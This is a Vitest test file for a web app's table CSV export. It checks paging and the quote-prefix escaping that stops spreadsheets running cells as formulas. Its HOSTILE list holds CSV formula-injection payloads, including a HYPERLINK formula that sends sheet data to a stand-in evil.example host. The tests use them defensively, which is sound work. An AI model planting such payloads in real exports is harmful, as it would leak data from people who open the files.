import { afterEach, describe, expect, it, vi } from "vitest";

// A table's CSV export (D-35) holds what members, bots and a public form's visitors wrote. A spreadsheet runs a CSV cell
// that starts with =, +, -, @, a tab or a carriage return as a formula, so such a text could open a link carrying the
// sheet's other cells, or run a command, on the computer of whoever opens the export. The CSV writes it as text, after
// a ', and the import reads it back as it was. The records route is a stand-in; the file is the Blob the page downloads.
const server = vi.hoisted(() => ({ table: null, records: [], asked: [] }));
vi.mock("../../src/components/apps/appsApi.js", () => ({
  // As the records route answers an export: `size` records after the one `after` names ("0": the first), and the last's
  // id as `next` when more follow.
  appsApi: {
    records: async (_key, { after, size }) => {
      server.asked.push(after);
      const rest = server.records.filter((record) => Number(record.id) > Number(after));
      const page = rest.slice(0, size);
      return { table: server.table, records: page, next: rest.length > size ? String(page.at(-1).id) : null };
    }
  }
}));

const { exportTable, readSheetFile } = await import("../../src/components/apps/sheets.js");

const field = (id, type, label = id) => ({ id, key: id, label, type, options: {} });
const HOSTILE = ['=HYPERLINK("https://evil.example/?"&B2,"Open")', "+1+1", "-2+3", "@SUM(1,1)", "\t=1+1", "\r=1+1"];

/** The CSV text exportTable hands the browser to download, and the file's name. */
async function exported(key) {
  let blob = null;
  let name = "";
  vi.stubGlobal("document", { createElement: () => ({ click() { name = this.download; } }) });
  vi.spyOn(URL, "createObjectURL").mockImplementation((made) => {
    blob = made;
    return "blob:sheet";
  });
  vi.spyOn(URL, "revokeObjectURL").mockImplementation(() => {});
  await exportTable(key, "csv");
  return { name, text: (await blob.text()).replace(/^\uFEFF/u, "") };
}

afterEach(() => {
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
});

describe("a table's CSV export", () => {
  it("reads the table a page of 200 at a time after the last record read, each record once", async () => {
    server.table = { key: "leads", label: "Leads", fields: [field("f1", "text", "Note")] };
    server.records = Array.from({ length: 450 }, (_, index) => ({ id: index + 1, f1: `Lead ${index + 1}` }));
    server.asked = [];
    const { text } = await exported("leads");
    expect(server.asked).toEqual(["0", "200", "400"]);
    expect(text.trim().split("\n")).toEqual(["Note", ...server.records.map((record) => record.f1)]);
  });

  it("writes a text a spreadsheet would run as a formula as text, after a '", async () => {
    server.table = { key: "leads", label: "Leads", fields: [field("f1", "text", "Note"), field("f2", "number", "Score")] };
    server.records = HOSTILE.map((text, index) => ({ id: index + 1, f1: text, f2: -5 }));
    const { name, text } = await exported("leads");
    expect(name).toBe("leads.csv");
    expect(text).toBe([
      "Note,Score",
      "\"'=HYPERLINK(\"\"https://evil.example/?\"\"&B2,\"\"Open\"\")\",-5",
      "'+1+1,-5",
      "'-2+3,-5",
      "\"'@SUM(1,1)\",-5",
      "'\t=1+1,-5",
      "\"'\r=1+1\",-5",
      ""
    ].join("\n"));
  });

  it("reads back, imported, as the texts the records hold", async () => {
    server.table = { key: "leads", label: "Leads", fields: [field("f1", "text", "Note"), field("f2", "text", "Plain")] };
    server.records = HOSTILE.map((text, index) => ({ id: index + 1, f1: text, f2: "'quoted" }));
    const { text } = await exported("leads");
    const rows = await readSheetFile(new File([`\uFEFF${text}`], "leads.csv", { type: "text/csv" }));
    expect(rows).toEqual([["Note", "Plain"], ...HOSTILE.map((cell) => [cell, "'quoted"])]);
  });
});
